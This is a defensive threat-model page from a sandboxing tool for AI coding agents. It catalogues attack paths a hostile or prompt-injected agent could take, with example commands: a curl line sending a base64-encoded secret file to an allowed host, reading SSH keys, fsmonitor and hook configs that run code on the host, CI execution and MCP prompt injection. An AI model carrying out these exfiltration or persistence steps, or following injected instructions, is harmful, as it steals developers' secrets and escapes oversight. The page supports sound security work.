---
title: Attack paths
weight: 100
---

This page lists every attack path we found for zero that is not fully blocked. Each path has a number (P01 to P46). Numbers are never reused: a new path gets the next number, a row in the index and a row in its section.

The design-level threat model is `docs/architecture/14-threat-model-and-attack-paths.md`; the target layers are in `docs/architecture/28-target-architecture.md`. Caveats (C numbers) are in `ai-docs/caveats.md`. The attack tests that check these paths are in `tests/attacks/`. The catalog of attack sources (A, X) is `F07 catalog.md`; the practices zero assumes around it are in `gitops-manifesto.md`.

Contents:
- [What a rogue agent can do](#what-a-rogue-agent-can-do)
1. [Index](#1-index)
2. [Sandbox runtime and host](#2-sandbox-runtime-and-host)
3. [Egress and credentials](#3-egress-and-credentials)
4. [Forge, CI and the developer's checkout](#4-forge-ci-and-the-developers-checkout)
5. [Gateway bind mounts and input directories](#5-gateway-bind-mounts-and-input-directories)
6. [Origins of agent corruption](#6-origins-of-agent-corruption)
7. [P14 in depth: CI is code execution outside the sandbox](#7-p14-in-depth-ci-is-code-execution-outside-the-sandbox)
8. [Open, not tested yet](#8-open-not-tested-yet)

## What a rogue agent can do

Assume the agent is hostile: an injected prompt, a poisoned dependency or a plain model error turned it against you. This is everything we found it can try, with an example, and whether it still works in a zero sandbox (OpenShell 0.1.10). Details and proof per path in the index below.

### Still possible inside the sandbox

| Goal | Example | Why it still works | Path |
|---|---|---|---|
| Send your data out | `curl "https://allowed-host/search?q=$(base64 < src/secret.go)"` | any allowed host can carry data in the query, path or body; only fewer hosts and tight rules narrow it | [P07](#p07) |
| Use its own key on an allowed host | `curl -H "Authorization: Bearer <attacker key>" https://allowed-host/...` | OpenShell matches no headers; on GitLab only the workspace's own projects are reachable | [P02](#p02) |
| Get the placeholder resolved where it is reflected | put the placeholder into another header or the query of the bound host | the supervisor resolves it in any header; responses are not filtered | [P04](#p04) |
| Run code on your machine later | commit `.pre-commit-config.yaml`, `.envrc`, `Makefile`, `.vscode/tasks.json`, a `go:generate` line; you check out the branch and run tools | the change is a normal commit; only your review stops it | [P13](#p13), [P17](#p17) |
| Run code in CI | change `.gitlab-ci.yml` or a test, push to `zero/<workspace>` | blocked by `ci.skip` unless `ci.run` is approved or a human starts the pipeline | [P14](#p14) |
| Get wider rules approved | widen the workspace's `policy:` block (or the rules a repo brings) and hope you approve without reading | `zero up` asks before widening; a quick "y" is enough | [P16](#p16) |
| Reach live systems through config | change `qa/<service>/values.yaml` to point at the live database; a human merges it | looks like a normal fix | [P37](#p37) |
| Show you content that attacks your tools | markdown, HTML or workspace settings opened with `zero opencode --web` / VS Code | not tested | [P18](#p18) |
| Spam or burn quota | hundreds of branches below `zero/<workspace>`, MRs, model calls | inherent; limited by the token's projects and time | [P23](#p23) |
| Hurt only itself | fill the disk, use all memory | no disk quota; the sandbox dies, the host is protected by cgroup limits | [P06](#p06), [P08](#p08) |
| Learn about the host | read `/proc/mounts`, `/etc/hosts`, kernel version | shared kernel; container setup shows user name and paths | [P09](#p09) |
| Force-push its own branch | `git push -f origin zero/<workspace>` | allowed: the session branch is the agent's | [P25](#p25) |

### Blocked by zero

| Goal | Example | What blocks it | Path |
|---|---|---|---|
| Read your home, SSH keys, other repos | `cat ~/.ssh/id_ed25519` | own file system in the sandbox | [P03](#p03) |
| Reach any host | `curl https://evil.example` | the sandbox proxy allows only the rules' hosts | [P10](#p10) |
| Read its GitLab access | `env`, read files | the sandbox holds a placeholder; with the identity part not even that | [P38](#p38) |
| Push to `main`, tags, other branches, delete branches | `git push origin HEAD:main` | push gate: `zero/<workspace>` only; direct push to GitLab refused | [P25](#p25) |
| Touch other GitLab projects | API call or `git fetch` of another project | access limited to the workspace's projects, other paths refused | [P02](#p02) |
| Use your provider keys | read the model key | one key per workspace in the model proxy; provider keys never enter the sandbox | — |
| Get code run by copying files back | `.git/config` with `core.fsmonitor`, absolute symlinks | zero never copies repositories back; work returns by push | [P01](#p01), [P05](#p05) |
| Read the stash through the bundle | `git stash -u` carried `.env` | fixed in #116 | [P36](#p36) |

### Only with a bug or a foothold outside the sandbox

Sandbox breakout through a kernel or container bug ([P03](#p03)), a GitLab permission bug ([P19](#p19), [P20](#p20)), a token left after a crash ([P21](#p21)), another local process on the forward port ([P22](#p22)), unsigned images and zero's own supply chain ([P11](#p11), [P24](#p24)), the gateway client key ([P32](#p32), [P33](#p33)), the forge token kept by zero with the identity part ([P38](#p38)), look-alike token names after a copied or edited state ([P39](#p39)).

## 1. Index

Severity: high, medium, low, inherent (cannot be closed, only narrowed), origin (where corruption comes from, section 6).
Evidence: proven = reproduced by a test or run; reasoning = not tested.

Effort: what it takes to exploit the path, from least to most. Classified by judgement on 2026-11-17, not measured.

| Effort | Needs | Example |
|---|---|---|
| E1 | a user mistake, no attacker | secret left in an input directory |
| E2 | a corrupted agent only (one injected prompt), using what it is allowed to do | data in the query of an allowed endpoint |
| E3 | a corrupted agent plus a normal step by the developer (check out, approve, download, start a pipeline, allow an endpoint) | committed hook config runs on the host |
| E4 | a foothold or preparation outside the sandbox (process on the host, published package or image, tampered provider) | malicious Go module |
| E5 | an exploit or a bug in a dependency (kernel/container CVE, forge permission bug) | sandbox breakout |

By effort: E1 P12 P30 P31 P34 P35 P44 · E2 P02 P04 P06 P07 P08 P09 P15 P23 P25 P26 P27 P46 · E3 P01 P05 P10 P13 P14 P16 P18 P36 P37 P42 P45 · E4 P11 P17 P21 P22 P24 P28 P29 P32 P33 P38 P43 · E5 P03 P19 P20.

"Practice: F1, C1, …" in a mitigation cell names the rules in [gitops-manifesto.md](https://github.com/Breee/z3r0/blob/main/docs/gitops-manifesto.md) that close or narrow the path. They are practices of the team or platform, not controls zero enforces, unless the manifesto says so.
P14 was E2 before the push gate added `ci.skip` (#102) and is E2 again where `ci.run` is approved; there the gate still skips the pipeline while the branch changes a pipeline definition file (#126, ADR 0045).

| # | Severity | Effort | Path | Evidence | Section |
|---|---|---|---|---|---|
| <a id="p01"></a>P01 | high | E3 | Sandbox-written `.git/config` executes on host after `sandbox download` | proven | 2 |
| <a id="p02"></a>P02 | high | E2 | Foreign API key sent to an allowed endpoint | proven | 3 |
| <a id="p03"></a>P03 | high | E5 | Sandbox breakout to the gateway user | proven (blast radius) | 2 |
| <a id="p04"></a>P04 | high | E2 | Placeholder laundering on a bound endpoint | proven | 3 |
| <a id="p05"></a>P05 | medium | E3 | Absolute symlink survives `sandbox download` | proven | 2 |
| <a id="p06"></a>P06 | medium | E2 | Disk fill, no quota | proven | 2 |
| <a id="p07"></a>P07 | inherent | E2 | Data in query/path/body of an allowed endpoint | proven | 3 |
| <a id="p08"></a>P08 | low | E2 | Memory hog kills the sandbox | proven | 2 |
| <a id="p09"></a>P09 | low | E2 | Info leaks from /proc, /etc/hosts, kernel | proven | 2 |
| <a id="p10"></a>P10 | low | E3 | Non-HTTP / `tls: skip` endpoints uninspected | docs only | 3 |
| <a id="p11"></a>P11 | low | E4 | Unsigned image from an allowed registry | policy review | 2 |
| <a id="p12"></a>P12 | low | E1 | Same-name sandbox recreate right after delete | observed | 2 |
| <a id="p13"></a>P13 | high | E3 | Agent-committed hook/tool configs run on host checkout | reasoning | 4 |
| <a id="p14"></a>P14 | high | E3 | Agent code runs in CI on push | proven (#102) | 4, 7 |
| <a id="p15"></a>P15 | high | E2 | Prompt injection via forge content or dependencies | reasoning | 4 |
| <a id="p16"></a>P16 | medium | E3 | Widening of the workspace policy gets approved without reading, approval fatigue | reasoning | 4 |
| <a id="p17"></a>P17 | medium | E4 | Malicious Go module runs on host or CI | reasoning | 4 |
| <a id="p18"></a>P18 | medium | E3 | Agent content rendered in host browser / VS Code | reasoning | 2 |
| <a id="p19"></a>P19 | medium | E5 | GitLab MCP tool ignores project scope | unverified | 4 |
| <a id="p20"></a>P20 | medium | E5 | Token inherits the developer's role | accepted | 4 |
| <a id="p21"></a>P21 | low | E4 | Token not revoked after crash or host loss | by design | 3 |
| <a id="p22"></a>P22 | low | E4 | Local process connects to the forward port | reasoning | 2 |
| <a id="p23"></a>P23 | low | E2 | Resource abuse (branches, MRs, pipelines, quota) | inherent | 4 |
| <a id="p24"></a>P24 | low | E4 | Supply chain of zero itself | accepted | 2 |
| <a id="p25"></a>P25 | high | E2 | Agent changes branches other than its session branch | closed by the push gate | 4 |
| <a id="p26"></a>P26 | origin | E2 | Untrusted text the agent reads | reasoning | 6 |
| <a id="p27"></a>P27 | origin | E2 | Poisoned instructions in the repo | accepted | 6 |
| <a id="p28"></a>P28 | origin | E4 | Tool and plugin supply chain | reasoning | 6 |
| <a id="p29"></a>P29 | origin | E4 | Model or provider | reasoning | 6 |
| <a id="p30"></a>P30 | origin | E1 | The human | reasoning | 6 |
| <a id="p31"></a>P31 | origin | E1 | Plain model error | reasoning | 6 |
| <a id="p32"></a>P32 | medium | E4 | Gateway client key holder bind-mounts gateway user files | reasoning | 5 |
| <a id="p33"></a>P33 | medium | E4 | Gateway client key holder attaches any podman volume | reasoning | 5 |
| <a id="p34"></a>P34 | low | E1 | Secret in an input directory under an unknown name | by design | 5 |
| <a id="p35"></a>P35 | low | E1 | Input directory content carries instructions | reasoning | 5 |
| <a id="p36"></a>P36 | low | E3 | Repo bundle carries the stash into the sandbox | fixed #116 | 4 |
| <a id="p37"></a>P37 | high | E3 | Merged gitops change points a lower environment at live data | reasoning | 4 |
| <a id="p38"></a>P38 | med | E4 | With the identity part: a process of the login user reads the forge token zero keeps in its state | accepted | 4 |
| <a id="p39"></a>P39 | med | E4 | Look-alike token names: a copied or edited state (same hostname and machine id) makes zero's orphan sweep revoke the user's live tokens of another machine | open (#236) | 4 |
| <a id="p40"></a>P40 | med | E3 | A tool grant of one workspace stays after the workspace has no tool, or a tool server is reachable from a workspace that did not list it (ToolProvider Grant/Revoke, ADR 0084) | Tools of another workspace; a tool credential left outside its grant | unit test of Grant/Revoke planned (#178 PoC pending) | 4 |
| <a id="p41"></a>P41 | med | E4 | Without the model proxy the tool credential would have to enter the sandbox to reach an MCP server (agentgateway path without SPIRE) | Tool credential readable by the agent | ADR 0084 rule 2 forbids it; PoC not run (#178) | 4 |
| <a id="p42"></a>P42 | med | E3 | A repo branch carries an opencode MCP block (`.opencode/`); the sandbox opencode starts that server when the repo config is loaded | Process or remote server chosen by the repo, not the workspace policy | open (#297); zero does not read the file; sandbox load not proven (PoC 1 NOT RUN) | 4 |
| <a id="p43"></a>P43 | med | E4 | A global MCP definition in `~/.config/zero` has the same name as a workspace server and silently replaces it | Workspace uses another server than its policy lists | open (#297); no clash check yet (PoC 2 NOT RUN) | 4 |
| <a id="p44"></a>P44 | low | E1 | A token value is pasted into `policy.mcp` instead of an env var name | Secret in a policy file that is committed or shown | open (#297); no lint yet | 4 |
| <a id="p45"></a>P45 | med | E3 | A role lists an MCP server that the workspace policy does not allow | Role reaches a server outside the policy | open (#297); fail-closed rule not built (PoC 3 NOT RUN) | 4 |
| <a id="p46"></a>P46 | med | E2 | A remote https MCP server returns hostile tool descriptions or results that the agent follows | Prompt injection through a tool, under an allowed server | open (#297); https does not help; same as P26 | 4 |
| <a id="p47"></a>P47 | med | E2 | A GitLab or Kubernetes MCP server is reachable from the sandbox directly (port open, token in a URL) and the agent calls it without the proxy | Tool called outside the policy | reasoning (ADR 0098 path 2/3); PoC not run | 4 |
| <a id="p48"></a>P48 | med | E4 | A token for the GitLab MCP server or the Kubernetes server leaks into the sandbox through a config, an error or a log | Upstream credential read by the agent | reasoning; ADR 0098 rule 1; token only in the MCP host's env or file | 4 |
| <a id="p49"></a>P49 | high | E3 | The GitLab token for the read server has write permissions (e.g. Merge Request Create, Repository Push), so a tool call writes. The `mcp` OAuth scope alone is not checked per action | Write through a read-only server | reasoning; ADR 0098 rule 1 (fine-grained PAT, read permissions only); GitLab 19.7 docs; per-tool permissions unproven | 4 |
| <a id="p50"></a>P50 | high | E3 | kubernetes-mcp-server with read_only=true still reads Secrets (docs: read_only keeps readOnlyHint tools that read any object the identity can get) | Secret values in the agent's context | reasoning; `view` has no Secret rule (checked; Kubernetes RBAC docs say the same); denied_resources Secret entry as second layer; the readOnlyHint quote is unproven here | 4 |
| <a id="p51"></a>P51 | med | E4 | A LiteLLM key with no mcp_servers list (or allow_all_keys: true on a server) sees the GitLab or Kubernetes tools | Key reaches a server outside its grant | reasoning; artifacts server on the dev cluster has allow_all_keys: true (checked); fix: set false for the new servers | 4 |
| <a id="p52"></a>P52 | med | E2 | Hostile content in an issue, MR or pod log instructs the agent to call a tool (prompt injection through a read tool) | Agent acts on untrusted instructions | accepted: read-only limits the effect; P46 class | 4 |
| <a id="p53"></a>P53 | med | E3 | A long-lived Kubernetes ServiceAccount token (kubectl create token without --duration, or a Secret-based token) is kept on the host | Token stays valid after the grant ends | reasoning; ADR 0098 consequence; bounded token and revoke on zero rm | 4 |
| <a id="p54"></a>P54 | med | E4 | The GitLab MCP token of a workspace is not revoked when the workspace is removed, so it stays valid at the forge | Token outlives the grant | reasoning; same class as P17/P40; revoke on zero rm to build | 4 |
| <a id="p55"></a>P55 | low | E1 | A user writes a token value into the MCP config (token_env expected, value pasted) | Secret in a shared or committed file | reasoning; same as P44 for MCP config; lint to build | 4 |
| <a id="p56"></a>P56 | high | E4 | The LiteLLM master key (or the host admin key) reaches a sandbox, so the sandbox can call the proxy admin API and mint keys | Admin access from the sandbox | accepted in part: ADR 0049 amendment (2026-11-27): egress allows model routes only; admin API refused in a run (403); a sandbox key may still call admin routes if its user is admin | 4 |

## 2. Sandbox runtime and host

P01–P12 source: F02, F03, F08 runs. P18, P22, P24: recorded 2026-11-10 for the zero workflow (scenario `scenarios/go-container-gitlab.md`), not proven.

| # | Severity | Path | Impact | Proof / status | Mitigation | Ref |
|---|---|---|---|---|---|---|
| P01 | high | Sandbox writes `.git/config` (core.fsmonitor, hooksPath, sshCommand, pager…) → user runs `sandbox download` → `git status` on host | Code exec as host user → ~/.ssh, podman, gateway secrets | `tests/attacks/run.sh` dl:git-fsmonitor-host-exec | Never copy raw `.git` back; return work via git push/MR or patch | C20, X01 |
| P03 | high | Sandbox breakout (kernel/container CVE) → host user `openshell` (since F09; before: the login user) | as openshell: gateway db + KEK = all provider secrets, its podman. Before F09 also: ssh key+agent, gh/glab/docker tokens, podman socket; docker group = host root | `tests/breakout/blast-radius.sh` (14 findings) | Gateway + podman as dedicated user (D06, F09); VM driver; short-lived creds | C13, C25, A18, C24 |
| P05 | medium | Absolute symlink in workspace (e.g. → ~/.ssh) survives `sandbox download` | Host tools following the link read/write host files | dl:abs-symlink-kept GAP | Don't download; or strip symlinks after download | C21, X02 |
| P06 | medium | Disk fill: no quota on sandbox overlay/workspace | Host disk full (DoS) | res:no-disk-quota GAP | Quota on podman storage of gateway user (F09) | C22, C12(cat) |
| P08 | low | Memory hog → sandbox OOM-killed, no restart | Work in sandbox lost (host safe) | res:oom-kills-sandbox GAP | Push work early | C23 |
| P09 | low | Info leaks: /proc/mounts + mountinfo (username, host paths), /etc/hosts (hostname, LAN IP), kernel version | Recon for P03 | `tests/containment/run.sh`, info:* | Patch kernel; VM driver | C11, C24 |
| P11 | low | Unsigned image from an allowed registry | Malicious image runs as sandbox | policy.json review; since OpenShell 0.1.10 the list holds `quay.io/ai-openshell` (ADR 0063), the source of the supervisor image, which with the identity part receives the sandbox's identity (ADR 0068) | sigstore/GPG verification | C08, C17(cat) |
| P12 | low | Same-name sandbox recreate right after delete | Stale state / failed run | observed in F02 | Unique names | C14, X07 |
| P18 | medium | Agent-generated content rendered in host browser (`zero opencode --web`) or VS Code client (`zero vscode`): markdown/HTML, workspace settings, extension recommendations | Exec/phishing in host UI process | not tested | — | X08, F05 |
| P22 | low | Other local host user/process connects to forward port 127.0.0.1:<port> | Needs password (0600 file in state); brute force possible, no rate limit known | not tested | — | F17 |
| P24 | low | Supply chain of zero itself: OpenShell tarballs checksum-only, uniget images `insecureAcceptAnything` (digest-pinned), local dev image | Malicious runtime/tooling | accepted for now | — | C41, ADR 0021 |

## 3. Egress and credentials

| # | Severity | Path | Impact | Proof / status | Mitigation | Ref |
|---|---|---|---|---|---|---|
| P02 | high | Agent sends its own/attacker API key (Authorization, X-Api-Key, ?api_key) to an allowed endpoint | Data exfil into attacker account on a legit service (e.g. LLM provider) | `pocs/03-credential-placeholder/run.sh` foreign-* FAIL | Query deny rules; upstream request (`../ai-docs/upstream/`); own egress gateway (F10) | C18, X10 |
| P04 | high | Placeholder laundering: agent puts placeholder in query / any other header / basic auth on the bound endpoint; upstream echoes or stores it | Real secret returned to agent | `tests/attacks/run.sh` launder:* GAP | Never bind creds to reflecting endpoints; tight path/query rules | C17, C27, X04 |
| P07 | inherent | Data in query/path/body of any allowed endpoint | Source/arch exfil | exfil:data-in-query GAP | Few endpoints, read-only, tight path/query rules, Z3R0 audit | C19, A11, X03 |
| P10 | low | Non-HTTP / `tls: skip` endpoints: no L7 check, no credential rewrite | Uninspected channel if such endpoint is allowed | docs only | Don't allow such endpoints | C15, C19(cat) |
| P21 | low | Sandbox crash or host loss without `zero rm` → token not revoked | Valid token in gateway credential store up to 1 day | by design (expiry); a token of a setup or renewal that stopped half way is found by its label and revoked by the next `zero up`, `zero down` or `zero rm` (#138) | — | C35 |

## 4. Forge, CI and the developer's checkout

Recorded 2026-11-10 for the zero workflow, not proven unless noted. Recorded, not necessarily handled. Scenario: `scenarios/go-container-gitlab.md`.

| # | Severity | Path | Impact | Proof / status | Mitigation | Ref |
|---|---|---|---|---|---|---|
| P13 | high | Agent commits hook/tool configs (`.pre-commit-config.yaml`, `.husky/`, `lefthook.yml`, `.envrc`, `.vscode/tasks.json`, `Makefile`, `go:generate`, tests) → developer checks out the branch on the host and runs tooling | Code exec as login user, full host blast radius | reasoning; `.git/hooks`/`.git/config` do not travel (F12) | — Practice: F10, H2. | C42 |
| P14 | high | Agent pushes to its session branch → pipeline starts automatically and runs agent-written code (`.gitlab-ci.yml`, tests, Makefile, scripts, Dockerfile) on a runner outside the sandbox. Detail: section 7 | Exfil of CI secrets and the repo, abuse of job token / OIDC / runner | tested 2026-11-16 (#102) and 2026-11-23 (#134), see section 7 | Push gate adds `ci.skip` unless `ci.run` is approved (ADR 0035); the agent cannot open a merge request without `ci.run`: capability not in the default set, push options refused by the gate (ADR 0044, #134); with `ci.run` the pipeline is skipped while the session branch changes a pipeline definition file (ADR 0045, #126); `zero doctor` fails on unprotected project CI variables Practice: F9, C1, C3, C4, C5, C6, C7, C8, C9, Z2. | ADR 0034, #101 |
| P15 | high | Prompt injection via GitLab content the agent reads (issues, MR comments, job logs, MCP results) or via dependencies/READMEs | Agent performs attacker's actions within its permissions | inherent, not tested | — Practice: F11. | A07, F04, P26 |
| P16 | medium | A wider policy reaches the approval prompt unread (approval fatigue); the agent cannot write the workspace config, so this needs the developer to take a widening from a branch or a suggestion | Broader egress/token scope for next sandbox | design (§7a), not built | — Practice: F4, F5, F9, Z3. | X06 |
| P17 | medium | Malicious Go module via allowed `proxy.golang.org` → `go.sum` committed → host or CI build runs it | Code exec in CI / on host (sandbox itself contained) | reasoning | — Practice: C14, C15, C16, G7, G8. | P13 |
| P19 | medium | GitLab MCP tools run with user-scoped `execute_mcp_tool`; some tool may not check the project scope | Read/act on other projects of the user | unverified | — | ADR 0020 |
| P20 | medium | Token inherits the developer's role (Maintainer); fine-grained permissions are the only limit — a GitLab bug or new implicit permission widens it | Merge/settings change | accepted (ADR 0020), merge not tested | — | ADR 0020 |
| P23 | low | Resource abuse: many branches/MRs/pipelines, model quota burn | CI minutes, cost, noise | inherent | — | — |
| P25 | high | Agent pushes to, force-pushes or deletes unprotected branches other than its session branch (token not branch-scoped) | Colleague work lost or tampered | tested 2026-11-23 (`tests/attacks/forge.sh`): refused; force-push on the own session branch stays possible | Push gate: only `zero/<name>` and below, no delete (ADR 0030); direct push to the forge blocked by policy. Force-push on the own session branch is not a gate matter (decided 2026-11-23): approvals are removed by new commits (F7). Practice: F1, F2, F7, Z1. | C43, #95 |
| P36 | low | A repo directory is added while the agent runs; the bundle in `/tmp/.zero.bundle` was built with `--all` and carried `refs/stash` (a `git stash -u` holds untracked files such as `.env`); the agent copies the bundle before it is deleted | Stashed secrets readable by the agent | bundle content shown on the host (#116), sandbox side not run | fixed #116: bundle holds branches, tags and HEAD only Practice: G5, G6. | #116, spec §6.1 |
| P37 | high | In a gitops repo the agent changes an allowed file of a lower environment (`qa/<service>/values.yaml`, extra manifests) so that the qa service uses live data: live database host, live secret reference, live bucket. The change looks like a normal config fix; a human merges it. The agent then reads live data through its qa read access (logs, config) | Live data reaches the agent and the model provider without any live access granted | reasoning only (2026-11-19) | open: path rules do not judge content; merge request review is the only control; candidate guards on the platform side: docs/scenarios/kubernetes-hardening.md (untested) zero's side: zero decides what is in the sandbox, not what a merged change does in a cluster; the control is the platform's (network policies, admission policies such as Kyverno or OPA), decision 2026-11-24, hardening from zero's side later. Practice: F9, C17, C18, G2, G3, G9, G10, D1, D2, D3, K3, K4, K6, K7, K8, K9, K10. | #124 |
| P38 | med | With the identity part zero keeps each sandbox's forge token in a file of the login user (`forge.secret`, mode 0600) and zero-cp's gate adds it to fetch and push (ADR 0070). A process running as the login user reads it; before, the token lay in OpenShell's store under the system user | Access to the workspace's projects with the sandbox's permissions until the token ends (one to two days) | by design; from the sandbox tested 2026-12-01 (`tests/attacks/forge.sh`): gate without the granted token 403, token endpoint without the identity 401, token in no environment or file of the sandbox | token limited to the workspace's projects and the rules' permissions, revoked at `zero down` / `zero rm`; the login user already holds the wider `glab` login | ADR 0070, #199 |
| P39 | med | zero decides "this machine's token" by the name suffix `@<hostname>/<machine-id>` (ADR 0075 rule 3). Neither part is secret: the hostname repeats across machines, the machine id is a state file that a backup restore, a state sync, a cloned VM or any process of the login user can copy or change. Two machines with the same suffix each sweep the other's live sandbox tokens as orphans | The user's own live sandbox tokens on another machine revoked (pushes fail); other users' tokens not reached (owner check, ADR 0075 rule 2) | reasoning (2026-12-16) | open: a random part per mint, recorded before the mint; zero acts only on exact recorded names, never on a pattern (#236) | #236, ADR 0075 |
| P40 | med | Grant of one workspace leaves its tool access after the workspace has no tool, or a server of another workspace is listed (ADR 0084). Proof planned, not run (#178). Mitigation: grant per workspace name, revoke on drop; tool credential outside the sandbox (ADR 0084 rules 2, 4) | Tools of another workspace; stale tool credential | reasoning | ADR 0084 | #178 |
| P41 | med | Without the model proxy the tool path needs an identity for the sandbox at agentgateway; a copied or shared identity lets another sandbox call the tools (ADR 0084 rule 3) | Tool calls under another workspace's identity | reasoning; PoC not run | ADR 0084 rule 3: identity per sandbox, checked by the gateway; open until PoC | #178 |
| P42 | med | A repo branch carries an opencode MCP block (`opencode.json` or `.opencode/`). zero does not read or copy it (ADR 0087 rule 1), but the sandbox opencode runs in the checkout and may still load it and start a server (see docs/research/153-mcp-threat-review.md, finding 3; unverified) | Process or remote server chosen by the repo, not the workspace policy | reasoning; PoC 1 NOT RUN (needs live sandbox) | ADR 0087 rule 1; P27, P28; repo file reported as not approved | #297 |
| P43 | med | A global MCP definition in `~/.config/zero` has the same name as a workspace server. Without a clash check the global one can replace the workspace entry | Workspace uses a server its policy did not list | reasoning; PoC 2 NOT RUN (needs `zero config check`) | ADR 0087 rule 3: clash is an error, no override; open: local-only vs ADR 0049 control plane | #297 |
| P44 | low | A token value is written into `policy.mcp` instead of the env var name | Secret in a policy file | reasoning | ADR 0087 rule 4: env var name only; lint not built | #297 |
| P45 | med | A role lists an MCP server that the workspace policy does not allow, so the role widens access | Role reaches a server outside the policy | reasoning; PoC 3 NOT RUN (needs live LiteLLM) | ADR 0087 rule 5: role subset, fail closed; LiteLLM key intersection | #297 |
| P46 | med | A remote https MCP server returns hostile tool descriptions or results. https does not make content trusted | Prompt injection through a tool of an allowed server | reasoning (same class as P26) | P26 controls; no MCP-specific control yet | #297 |
| P47 | med | A GitLab or Kubernetes MCP server is reachable from the sandbox directly (port open, token in a URL) and the agent calls it without the proxy | Tool called outside the policy | reasoning (ADR 0098 path 2/3); PoC not run |
| P48 | med | A token for the GitLab MCP server or the Kubernetes server leaks into the sandbox through a config, an error or a log | Upstream credential read by the agent | reasoning; ADR 0098 rule 1; token only in the MCP host's env or file |
| P49 | high | The GitLab token for the read server has write permissions (e.g. Merge Request Create, Repository Push), so a tool call writes. The `mcp` OAuth scope alone is not checked per action | Write through a read-only server | reasoning; ADR 0098 rule 1 (fine-grained PAT, read permissions only); GitLab 19.7 docs; per-tool permissions unproven |
| P50 | high | kubernetes-mcp-server with read_only=true still reads Secrets (docs: read_only keeps readOnlyHint tools that read any object the identity can get) | Secret values in the agent's context | reasoning; `view` has no Secret rule (checked; Kubernetes RBAC docs say the same); denied_resources Secret entry as second layer; the readOnlyHint quote is unproven here |
| P51 | med | A LiteLLM key with no mcp_servers list (or allow_all_keys: true on a server) sees the GitLab or Kubernetes tools | Key reaches a server outside its grant | reasoning; artifacts server on the dev cluster has allow_all_keys: true (checked); fix: set false for the new servers |
| P52 | med | Hostile content in an issue, MR or pod log instructs the agent to call a tool (prompt injection through a read tool) | Agent acts on untrusted instructions | accepted: read-only limits the effect; P46 class |
| P53 | med | A long-lived Kubernetes ServiceAccount token (kubectl create token without --duration, or a Secret-based token) is kept on the host | Token stays valid after the grant ends | reasoning; ADR 0098 consequence; bounded token and revoke on zero rm |
| P54 | med | The GitLab MCP token of a workspace is not revoked when the workspace is removed, so it stays valid at the forge | Token outlives the grant | reasoning; same class as P17/P40; revoke on zero rm to build |
| P55 | low | A user writes a token value into the MCP config (token_env expected, value pasted) | Secret in a shared or committed file | reasoning; same as P44 for MCP config; lint to build |
| P56 | high | The LiteLLM master key (or the host admin key) reaches a sandbox, so the sandbox can call the proxy admin API and mint keys | Admin access from the sandbox | accepted in part: ADR 0049 amendment (2026-11-27): egress allows model routes only; admin API refused in a run (403); keys of admin users stay a risk |

## 5. Gateway bind mounts and input directories

Added 2026-11-17 (#77, ADR 0039). Not proven unless noted. The agent itself gains no path: the mount is read-only for a non-root user (proven: write, delete, chmod, remount fail) and it cannot ask for mounts without the gateway client key.

| # | Severity | Path | Impact | Proof / status | Mitigation | Ref |
|---|---|---|---|---|---|---|
| P32 | medium | A host process with the user's gateway client key creates a sandbox with a bind mount of any path the gateway user can read (`--driver-config-json`), also read-write | Reads the gateway user's home: gateway TLS keys, stored GitLab and Copilot credentials. Before ADR 0039 the user could not read them | not run; follows from `enable_bind_mounts = true` | Upstream read-only upload (#112), then turn the three settings off again (#111) | C52, ADR 0039, #113 |
| P33 | medium | Same process attaches any existing podman volume (`resource_admission.enabled = false`) | Reads or changes another sandbox's workspace | not run | as P32 | C52, ADR 0039, #113 |
| P34 | low | Secret in an input directory under a name the pattern list does not know (`secrets.yaml`, `prod.tfvars`, a key inside a `.txt`) | Secret readable by the agent | by design: only names are matched | `.zeroignore`; summary on `zero up`; list widened and content scan decided against in #72 Practice: G5, Z4. | #72, spec §6.1 |
| P35 | low | Input content (specs, notes) carries instructions for the agent | Prompt injection, as P26 | not run | none; input directories are chosen by the developer | P26 |

## 6. Origins of agent corruption

Added 2026-11-16 (#108). Reasoning, not tested. Every path in sections 2–5 starts with an agent that does something its developer did not ask for. This section lists where that comes from. The model cannot reliably tell data from instructions, so the root cannot be closed; it can only be made smaller.

**Rule.** Never give one sandbox all three: untrusted input, access to secrets or private data, and an outbound channel. zero removes secrets (L2, L3) and most outbound channels (L1, L4, L5, 5a). Untrusted input is not limited by zero today.

| # | Origin | Example | Today | Gap |
|---|---|---|---|---|
| P26 | Untrusted text the agent reads (prompt injection) | issue or MR comment, web page, dependency README or source, log line, MCP tool result | egress allowlist limits what can be fetched (L1); the forge host is reachable for the workspace's projects only (ADR 0046): public projects of others cannot be read | content from non-members of the project reaches the agent unmarked (P15) |
| P27 | Poisoned instructions in the repo | `AGENTS.md`, skills, `.opencode/`, MCP config changed on a branch | MR review before merge (DevOps backbone) | accepted (ADR 0041): the agent loads these from the checked-out branch; which branch, and review, are the DevOps process's job. zero's limits (L1–L5, push gate) apply regardless Practice: F10. |
| P28 | Tool and plugin supply chain | MCP server, opencode plugin, skill, npm or Go module | dev image pinned by digest; registries only if allowed in the workspace's `policy:` block | plugins and MCP servers named in repo config are not checked; modules are not vetted (P17) Practice: C14, C15, C16. |
| P29 | Model or provider | backdoored model, tampered endpoint | model hosts are an explicit allowlist (zen, Copilot) | no approved-model list; model traffic content is not inspected Practice: K14, K15. |
| P30 | The human | careless or malicious prompt | accountability: every token and push carries the developer's identity; policy widening needs approval (#78) | none planned; this is the developer trust model Practice: F4, F5. |
| P31 | Plain model error | wrong command, wrong branch, deletes work | blast radius only: sandbox, session branch, no deletes | none possible at the root Practice: F11. |

### Candidate layers at the root

Not built. Decision 2026-11-16: record it, build later; follow-up issue #110. Trusted instructions (P27, #109) were dropped on 2026-11-18 (ADR 0041).

**Trusted instructions (P27) — not built, ADR 0041.** Agent configuration (`AGENTS.md`, skills, `.opencode/`, MCP config) would be taken from the protected default branch, not from the working branch. Rejected: which branch the agent runs on, and review of repo instructions, belong to the DevOps process.
- Mechanism as it was proposed: at `zero up` zero copies these paths from `origin/<default branch>` of the host checkout into the sandbox and makes them read-only for the agent; changes to them on a session branch take effect only after merge.
- Unknowns it left: which paths opencode and VS Code read (global and per project); whether the sandbox filesystem policy can make single paths inside the checkout read-only; how the developer tests a change to these files.
- Cost: a list of paths per agent tool that must be maintained; friction when working on the instructions themselves.

**Input provenance (P26).** Forge content written by people who are not project members is not handed to the agent, or is handed over marked as untrusted.
- Mechanism: a filter between the agent and the forge API/MCP that looks up the author of each issue, comment and MR description and drops or labels content from non-members.
